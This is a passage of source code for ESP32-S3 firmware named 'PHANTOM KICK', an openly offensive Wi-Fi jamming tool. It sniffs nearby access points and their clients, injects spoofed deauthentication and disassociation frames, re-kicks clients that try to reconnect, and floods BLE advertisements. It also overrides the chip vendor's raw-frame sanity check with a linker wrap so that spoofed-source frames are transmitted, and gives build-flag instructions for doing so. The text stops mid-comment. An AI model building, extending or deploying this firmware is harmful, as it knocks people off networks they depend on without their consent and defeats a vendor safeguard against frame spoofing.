/* =====================================================================
   ESP32-S3  P H A N T O M   K I C K   v3.7
   Deauth/Disassoc injection + adaptive re-kick + BLE adv flood
   SERIAL-ONLY CONTROL. No buttons. Driver log flood suppressed.
   ---------------------------------------------------------------------
   Type 'h' or 'menu' for the command list.

   !! REQUIRED BUILD FLAG !!
   -Wl,--wrap=ieee80211_raw_frame_sanity_check
   Without it every raw frame is rejected with ESP_ERR_INVALID_ARG and
   fps stays at 0. See 'wrap' command for the current state.
   ---------------------------------------------------------------------
   v3.3:
     - real esp_err_t capture + per-code histogram ('txerr')
     - channel-switch <-> injection serialization (recursive mutex + settle)
     - WIFI_IF_AP fallback, interface auto-probe ('iface sta|ap|auto')
     - client-aware channel scoring + sticky re-target when cli=0
     - truthful target reporting in the status line
     - 'reset' clears TX counters without touching the tables
   ---------------------------------------------------------------------
   v3.4:
     - txBudgetTry(): non-blocking budget, no more 1s stall under the mutex
     - hop moved inside the channel mutex; targets re-snapshotted after lock
     - softAP no longer pins ch1; working channel restored afterwards
     - probeIf() emits a well-formed deauth (reason + seq both set)
     - fps underflow after 'reset' killed via g_resetGen handshake
     - softAP failure now logged instead of silently falling through
   ---------------------------------------------------------------------
   v3.5:
     - client kick addr3 was the client MAC; now the AP BSSID (was ignored)
     - client kick sends deauth + disassoc, both directions
     - 'kicks' only increments when the burst actually transmitted
     - top error code shown in the status line
     - 'txprobe' command: probes STA/APSTA/AP and reports codes
     - auto-repair if TX stays dead (mode fix, promiscuous re-arm, reprobe)
     - promiscuous re-armed after every mode change
     - max_tx_power clamped to 80, return checked
     - SSID of only non-printables renders as <hidden>
     - no hop away from the sticky channel while clients are on it
   ---------------------------------------------------------------------
   v3.6:
     - SANITY-CHECK WRAP: ieee80211_raw_frame_sanity_check forced to OK,
       so spoofed-source deauth frames are accepted
     - country set to DE 1-13 so channels 12/13 stop being refused
     - setChannelSafe advances to the next channel on failure
     - discovery uses its own counter, no more wedging on one bad channel
     - 'wrap' command reports whether the linker wrap is active
   ---------------------------------------------------------------------
   v3.7:
     - repair throttled to 10s (it cannot fix a missing flag, was noisy)
     - wr= field in the status line, red-alarm boot block when wrap missing
     - attack prints all three build-flag routes when wrap is missing
   ===================================================================== */

#include <WiFi.h>
#include <esp_wifi.h>
#include <esp_wifi_types.h>
#include <esp_mac.h>
#include <esp_system.h>
#include <esp_log.h>
#include <stdarg.h>

#if __has_include(<esp_coexist.h>)
  #include <esp_coexist.h>
  #define HAVE_COEX 1
#endif

#define ENABLE_BLE 1
#if ENABLE_BLE
  #include <NimBLEDevice.h>
  extern "C" int ble_hs_id_set_rnd(const uint8_t *rand_addr);
#endif

/* ------------------- SANITY CHECK BYPASS (v3.6) --------------------- */
// FIX v3.6: esp_wifi_80211_tx() calls ieee80211_raw_frame_sanity_check()
// before queueing anything. That check rejects frames whose addr2 is not our
// own MAC, which is every single deauth we send. Declaring the real symbol
// here makes it an unresolved external, and the linker flag replaces every
// call site (including inside the closed-source libnet80211.a) with our
// wrapper, which always returns 0.
extern "C" int ieee80211_raw_frame_sanity_check(int, const void *, int, bool);
extern "C" int __wrap_ieee80211_raw_frame_sanity_check(int, const void *, int, bool);

extern "C" int __wrap_ieee80211_raw_frame_sanity_check(int ifx, const void *buf,
                                                       int len, bool auto_seq) {
  (void)ifx; (void)buf; (void)len; (void)auto_seq;
  return 0;
}

/* ------------------------------ TUNING ------------------------------ */
#define FW_NAME      "PHANTOM-KICK"
#define FW_VER       "3.7-S3"

#define LED_PIN      48          // -1 to disable
#define MAX_APS      48
#define MAX_CLI      24
#define AP_TTL_MS    10000
#define CLI_TTL_MS   6000
#define HOP_MS       90
#define BURST_AP     10
#define BURST_CLI    4
#define STATUS_MS    1000
#define DISC_MS      4000
#define KICK_LOG_MS  1000        // per-client log rate limit

// FIX: pacing + budget. 110us (~9k fps) far exceeds what the S3 TX queue
// can drain, so almost every frame came back ESP_ERR_NO_MEM. Pace at
// INTER_FRAME_US and hard-cap the offered rate per second.
#define INTER_FRAME_US     240
#define TX_BUDGET_PER_SEC  2400

// FIX: how long a seen client keeps its AP's channel sticky, and how often
// we force a sweep when nothing is visible on the current channel.
#define CLI_STICKY_MS      8000
#define FORCE_SWEEP_MS     2500
#define HUNT_LOG_MS        1500

// FIX: consecutive failures before the driver interface is re-probed.
#define CONSEC_FAIL_SWAP   25

// FIX v3.5: how long a totally dead TX path is tolerated before self-repair.
// FIX v3.7: raised to 10s. The repair does a mode change plus two probes and
// cannot fix a missing linker flag, so 3s was pure noise.
#define DEAD_TX_MS         10000

/* ------------------------------ STATE ------------------------------- */
struct ApEntry  { uint8_t bssid[6]; uint8_t ch; int8_t rssi; uint32_t seen; uint32_t kicks;
                  char ssid[33]; bool active; };
struct CliEntry { uint8_t mac[6];  uint8_t ap[6];  uint32_t seen; uint32_t kicks;
                  uint32_t lastLog; bool active; };

static ApEntry  g_aps[MAX_APS];
static CliEntry g_cli[MAX_CLI];
static portMUX_TYPE g_mux = portMUX_INITIALIZER_UNLOCKED;

volatile bool     g_attacking  = false;
volatile bool     g_wifiOn     = true;
volatile bool     g_btOn       = false;
volatile bool     g_hop        = true;
volatile bool     g_hwSeq      = true;
volatile uint8_t  g_ch         = 6;
volatile uint8_t  g_chMax      = 13;
volatile uint32_t g_txOk       = 0;   // FIX: now wifi-injection only
volatile uint32_t g_txFail     = 0;
volatile uint32_t g_bleTx      = 0;   // FIX: BLE kept separate so fps is honest
volatile uint32_t g_kicks      = 0;
volatile uint32_t g_fps        = 0;
volatile uint32_t g_lastKickTs = 0;
volatile uint32_t g_lastCliTs  = 0;

// FIX v3.4: bumped by 'reset' so loop() can re-baseline lastF in the same
// iteration instead of printing one underflowed fps line.
volatile uint32_t g_resetGen   = 0;

// FIX v3.5: how many clients are on the current channel right now. Used by
// nextChannel() to stop hopping away from a channel that is actively kicking.
volatile uint8_t  g_cliOnCh    = 0;

// FIX v3.6: set when a spoofed-source probe is accepted, i.e. the wrap works.
volatile bool     g_wrapOk     = false;
// FIX v3.7: one-shot so the alarm is printed once, not every probe.
volatile bool     g_wrapWarned = false;

// FIX: channel/injection serialization. Recursive so a burst can hold the
// lock while shoot() runs, and so selftest() from the loop task cannot
// interleave with a hop.
static SemaphoreHandle_t g_chMux = nullptr;
volatile bool g_chBusy = false;

// FIX: interface selection. Auto-detected at boot, promotable at runtime.
static wifi_interface_t g_txIf = WIFI_IF_STA;
static volatile bool    g_autoIf = true;
static volatile uint8_t g_consecFail = 0;

// FIX: sticky client channel + last-sweep bookkeeping for re-kick hunting.
static volatile uint8_t  g_lastCliCh = 0;
static volatile uint32_t g_lastSweep = 0;

// FIX: honest target reporting.
static uint8_t  g_tgtBssid[6] = {0};
static volatile bool     g_tgtValid = false;
static volatile uint32_t g_tgtTs    = 0;

// FIX: per-error-code histogram.
#define MAX_ERRC 12
struct ErrCount { esp_err_t code; uint32_t n; };
static ErrCount g_errHist[MAX_ERRC];
static portMUX_TYPE g_errMux = portMUX_INITIALIZER_UNLOCKED;

static QueueHandle_t g_evq = nullptr;
struct Ev { char t[88]; };
static void ev(const char *fmt, ...) {
  Ev e; va_list a; va_start(a, fmt);
  vsnprintf(e.t, sizeof(e.t), fmt, a);
  va_end(a);
  if (g_evq) xQueueSend(g_evq, &e, 0);
}

/* ---------------------------- UTILITIES ----------------------------- */
static inline void macStr(const uint8_t *m, char *o) {
  sprintf(o, "%02X:%02X:%02X:%02X:%02X:%02X", m[0],m[1],m[2],m[3],m[4],m[5]);
}

// FIX: printable name for every code we can plausibly get back, so the
// txerr histogram is readable instead of a list of numbers.
static const char *errName(esp_err_t e) {
  switch (e) {
    case ESP_OK:                return "ESP_OK";
    case ESP_FAIL:              return "ESP_FAIL";
    case ESP_ERR_NO_MEM:        return "ESP_ERR_NO_MEM";
    case ESP_ERR_INVALID_ARG:   return "ESP_ERR_INVALID_ARG";
    case ESP_ERR_INVALID_STATE: return "ESP_ERR_INVALID_STATE";
    case ESP_ERR_INVALID_SIZE:  return "ESP_ERR_INVALID_SIZE";
    case ESP_ERR_TIMEOUT:       return "ESP_ERR_TIMEOUT";
#ifdef ESP_ERR_WIFI_NOT_INIT
    case ESP_ERR_WIFI_NOT_INIT: return "ESP_ERR_WIFI_NOT_INIT";
#endif
#ifdef ESP_ERR_WIFI_NOT_STARTED
    case ESP_ERR_WIFI_NOT_STARTED: return "ESP_ERR_WIFI_NOT_STARTED";
#endif
#ifdef ESP_ERR_WIFI_IF
    case ESP_ERR_WIFI_IF:       return "ESP_ERR_WIFI_IF";
#endif
#ifdef ESP_ERR_WIFI_MODE
    case ESP_ERR_WIFI_MODE:     return "ESP_ERR_WIFI_MODE";
#endif
#ifdef ESP_ERR_WIFI_STATE
    case ESP_ERR_WIFI_STATE:    return "ESP_ERR_WIFI_STATE";
#endif
#ifdef ESP_ERR_WIFI_MAC
    case ESP_ERR_WIFI_MAC:      return "ESP_ERR_WIFI_MAC";
#endif
#ifdef ESP_ERR_WIFI_NVS
    case ESP_ERR_WIFI_NVS:      return "ESP_ERR_WIFI_NVS";
#endif
#ifdef ESP_ERR_WIFI_TX_DISALLOW
    case ESP_ERR_WIFI_TX_DISALLOW: return "ESP_ERR_WIFI_TX_DISALLOW";
#endif
    default:                    return "OTHER";
  }
}

// FIX v3.5: the single most frequent rejection reason, for the status line
// and the repair log.
static const char *topErrName() {
  const char *best = "none";
  uint32_t bestN = 0;
  portENTER_CRITICAL(&g_errMux);
  for (int i = 0; i < MAX_ERRC; i++)
    if (g_errHist[i].n > bestN) { bestN = g_errHist[i].n; best = errName(g_errHist[i].code); }
  portEXIT_CRITICAL(&g_errMux);
  return best;
}

// FIX: tally every rejected attempt, success or not, so the cause is visible.
static void tallyErr(esp_err_t e) {
  if (e == ESP_OK) return;
  portENTER_CRITICAL(&g_errMux);
  for (int i = 0; i < MAX_ERRC; i++) {
    if (g_errHist[i].n && g_errHist[i].code == e) { g_errHist[i].n++; portEXIT_CRITICAL(&g_errMux); return; }
  }
  for (int i = 0; i < MAX_ERRC; i++) {
    if (!g_errHist[i].n) { g_errHist[i].code = e; g_errHist[i].n = 1; portEXIT_CRITICAL(&g_errMux); return; }
  }
  portEXIT_CRITICAL(&g_errMux);
}

// FIX v3.7: the full three-route fix, printed where it is actually needed.
static void wrapHelp() {
  Serial.println("-----------------------------------------------------------");
  Serial.println("  RAW FRAMES ARE DISABLED: the linker wrap is not active.");
  Serial.println("  Add this build flag and recompile:");
  Serial.println("    -Wl,--wrap=ieee80211_raw_frame_sanity_check");
  Serial.println("  Arduino IDE 2.2+/cli : put that line alone in build_opt.h");
  Serial.println("                         in the sketch folder, then REOPEN");
  Serial.println("                         the sketch (the file list is cached).");
  Serial.println("  PlatformIO           : build_flags in platformio.ini");
  Serial.println("  Older IDE            : append it to compiler.c.elf.extra_flags");
  Serial.println("                         in platform.txt.");
  Serial.println("  Verify: reboot must print 'TX probe STA: ESP_OK wrap=ACTIVE'.");
  Serial.println("-----------------------------------------------------------");
}

static int ieChannel(const uint8_t *f, int len) {
  int i = 36;
  while (i + 2 <= len) {
    uint8_t id = f[i], l = f[i+1];
    if (id == 3  && l == 1 && i + 2 < len) return f[i+2];
    if (id == 61 && l >= 1 && i + 2 < len) return f[i+2];
    i += 2 + l;
    if (id == 0 && l == 0) break;
  }
  return 0;
}

static void parseSSID(const uint8_t *f, int len, char *out) {
  out[0] = 0;
  int i = 36;
  while (i + 2 <= len) {
    uint8_t id = f[i], l = f[i+1];
    if (id == 0 && i + 2 + l <= len) {
      int n = l > 32 ? 32 : l;
      for (int k = 0; k < n; k++) {
        char c = (char)f[i + 2 + k];
        out[k] = (c >= 0x20 && c <= 0x7E) ? c : '.';
      }
      out[n] = 0;
      // FIX v3.5: an SSID of nothing but dots is a UTF-8/binary SSID that
      // rendered unprintable - label it instead of printing a dot wall.
      bool allDots = (n > 0);
      for (int k = 0; k < n; k++) if (out[k] != '.') { allDots = false; break; }
      if (allDots) strcpy(out, "<hidden>");
      return;
    }
    i += 2 + l;
  }
}

static ApEntry *findAp(const uint8_t *b) {
  for (int i = 0; i < MAX_APS; i++)
    if (g_aps[i].active && !memcmp(g_aps[i].bssid, b, 6)) return &g_aps[i];
  return nullptr;
}
static ApEntry *claimAp(const uint8_t *b) {
  for (int i = 0; i < MAX_APS; i++)
    if (g_aps[i].active && !memcmp(g_aps[i].bssid, b, 6)) return &g_aps[i];
  for (int i = 0; i < MAX_APS; i++) {
    if (!g_aps[i].active) {
      memset(&g_aps[i], 0, sizeof(ApEntry));
      memcpy(g_aps[i].bssid, b, 6);
      g_aps[i].active = true; g_aps[i].seen = millis();
      return &g_aps[i];
    }
  }
  return nullptr;
}
static CliEntry *claimCli(const uint8_t *m, const uint8_t *ap) {
  for (int i = 0; i < MAX_CLI; i++)
    if (g_cli[i].active && !memcmp(g_cli[i].mac, m, 6)) return &g_cli[i];
  for (int i = 0; i < MAX_CLI; i++) {
    if (!g_cli[i].active) {
      memset(&g_cli[i], 0, sizeof(CliEntry));
      memcpy(g_cli[i].mac, m, 6); memcpy(g_cli[i].ap, ap, 6);
      g_cli[i].active = true; g_cli[i].seen = millis();
      return &g_cli[i];
    }
  }
  return nullptr;
}

/* --------------------------- RX CALLBACK ---------------------------- */
static void sniffer(void *buf, wifi_promiscuous_pkt_type_t type) {
  if (!g_attacking) return;
  const wifi_promiscuous_pkt_t *p = (const wifi_promiscuous_pkt_t *)buf;
  if (p->rx_ctrl.sig_len < 28) return;
  int len = p->rx_ctrl.sig_len - 4;
  const uint8_t *f = p->payload;
  uint8_t ftype = (f[0] >> 2) & 3;
  uint8_t sub   = (f[0] >> 4) & 0xF;

  /* beacons / probe responses -> harvest AP + SSID */
  if (ftype == 0 && (sub == 8 || sub == 5) && len >= 38) {
    char ssid[33];
    parseSSID(f, len, ssid);
    portENTER_CRITICAL(&g_mux);
    ApEntry *a = claimAp(f + 16);
    if (a) {
      int ch = ieChannel(f, len);
      if (ch >= 1 && ch <= 14) a->ch = ch;
      a->rssi = p->rx_ctrl.rssi; a->seen = millis();
      if (ssid[0]) strncpy(a->ssid, ssid, 32);
      else if (!a->ssid[0]) strcpy(a->ssid, "<hidden>");
    }
    portEXIT_CRITICAL(&g_mux);
    return;
  }

  /* auth / assoc / reassoc -> someone climbing back in */
  if (ftype == 0 && (sub == 11 || sub == 0 || sub == 2) && len >= 28) {
    portENTER_CRITICAL(&g_mux);
    ApEntry *a = findAp(f + 4);
    if (a) {
      CliEntry *c = claimCli(f + 10, f + 4);
      if (c) { c->seen = millis(); c->kicks++; }
      a->seen = millis();
      // FIX: stamp the client channel immediately from the RX path so the
      // sticky tracker has data even if the attack task is mid-hop.
      g_lastCliCh = a->ch; g_lastCliTs = millis();
    }
    portEXIT_CRITICAL(&g_mux);
    return;
  }

  /* data frames -> track live clients of our targets */
  if (ftype == 2 && len >= 28) {
    portENTER_CRITICAL(&g_mux);
    ApEntry *a = findAp(f + 4);
    if (!a) a = findAp(f + 16);
    if (a) {
      CliEntry *c = claimCli(f + 10, a->bssid);
      if (c) c->seen = millis();
      // FIX: same sticky stamp for data frames.
      g_lastCliCh = a->ch; g_lastCliTs = millis();
    }
    portEXIT_CRITICAL(&g_mux);
  }
}

/* --------------------------- INJECTION ------------------------------ */
static uint16_t g_seq = 0;

// FIX v3.4: txBudget() used to spin on vTaskDelay(1) until the window
// drained, which could hold the recursive channel mutex for a full second and
// stall selftest()/lock/iface. This version never blocks: it either grants a
// slot or reports "no". The caller decides whether to yield.
static bool txBudgetTry() {
  static uint32_t winStart = 0, winCount = 0;
  uint32_t now = millis();
  if (now - winStart >= 1000) { winStart = now; winCount = 0; }
  if (winCount >= TX_BUDGET_PER_SEC) return false;
  winCount++;
  return true;
}

// FIX: builds the frame, then walks STA/AP with hw-seq -> sw-seq -> other
// interface. Returns the *final* esp_err_t. Every rejected attempt is
// tallied, but g_txFail only increments when the whole chain fails, so a
// successful retry never shows up as a failure.
static esp_err_t shoot(const uint8_t *dst, const uint8_t *src,
                       const uint8_t *bssid, bool disassoc) {
  uint8_t f[26];
  f[0] = disassoc ? 0xA0 : 0xC0;
  f[1] = 0x00; f[2] = 0x00; f[3] = 0x00;
  memcpy(f + 4,  dst,   6);
  memcpy(f + 10, src,   6);
  memcpy(f + 16, bssid, 6);
  f[22] = 0x00; f[23] = 0x00;
  static const uint8_t rz[4] = { 2, 3, 4, 7 };
  uint16_t r = rz[esp_random() & 3];
  f[24] = r & 0xFF; f[25] = r >> 8;

  // FIX: never fire while the PHY is retuning.
  // FIX v3.4: kept as a belt-and-braces check, but the recursive channel
  // mutex is now the real guard - every shoot() caller holds it, so this
  // spin should always resolve on the first iteration.
  uint16_t spins = 0;
  while (g_chBusy && ++spins < 400) esp_rom_delay_us(10);

  // FIX v3.4: budget is non-blocking now. Bounded spin of <=4 ms (the window
  // is 1000 ms, so this is ~0.4% of the old worst case) then send anyway so
  // a burst never silently drops frames.
  uint8_t bspin = 0;
  while (!txBudgetTry()) {
    esp_rom_delay_us(80);
    if (++bspin > 50) break;
  }

  // FIX: primary attempt, hardware sequence numbering.
  esp_err_t e1 = esp_wifi_80211_tx(g_txIf, f, sizeof(f), g_hwSeq);
  if (e1 == ESP_OK) { g_txOk++; g_consecFail = 0; return ESP_OK; }
  tallyErr(e1);

  // FIX: back off harder when the queue says it is full.
  esp_rom_delay_us(e1 == ESP_ERR_NO_MEM ? INTER_FRAME_US * 3 : INTER_FRAME_US / 2);

  // FIX: software sequence retry on the same interface.
  g_seq = (g_seq + 1) & 0x0FFF;
  f[22] = g_seq & 0xFF; f[23] = (g_seq >> 8) & 0x0F;
  esp_err_t e2 = esp_wifi_80211_tx(g_txIf, f, sizeof(f), false);
  if (e2 == ESP_OK) { g_txOk++; g_consecFail = 0; return ESP_OK; }
  tallyErr(e2);

  // FIX: interface fallback. Triggered immediately on a WIFI_IF rejection
  // (that interface simply is not usable for raw TX) or after a run of
  // consecutive failures. A success promotes the working interface.
  bool tryAlt = (e1 == ESP_ERR_WIFI_IF || e2 == ESP_ERR_WIFI_IF);
  if (!tryAlt && ++g_consecFail >= CONSEC_FAIL_SWAP) { tryAlt = true; g_consecFail = 0; }

  esp_err_t e3 = e2;
  if (tryAlt) {
    wifi_interface_t alt = (g_txIf == WIFI_IF_AP) ? WIFI_IF_STA : WIFI_IF_AP;
    e3 = esp_wifi_80211_tx(alt, f, sizeof(f), false);
    if (e3 == ESP_OK) {
      if (g_autoIf && g_txIf != alt) {
        g_txIf = alt; g_consecFail = 0;
        ev("[*] tx iface promoted -> %s", alt == WIFI_IF_AP ? "AP" : "STA");
      }
      g_txOk++; g_consecFail = 0;
      return ESP_OK;
    }
    tallyErr(e3);
  }

  g_txFail++;
  return e3;
}

static const uint8_t BCAST[6] = { 0xFF,0xFF,0xFF,0xFF,0xFF,0xFF };

/* ------------------------- CHANNEL MANAGER -------------------------- */
// FIX: single serialized channel switch. Takes the recursive mutex, checks
// the return value, waits until esp_wifi_get_channel confirms the retune and
// only then clears g_chBusy. Failur
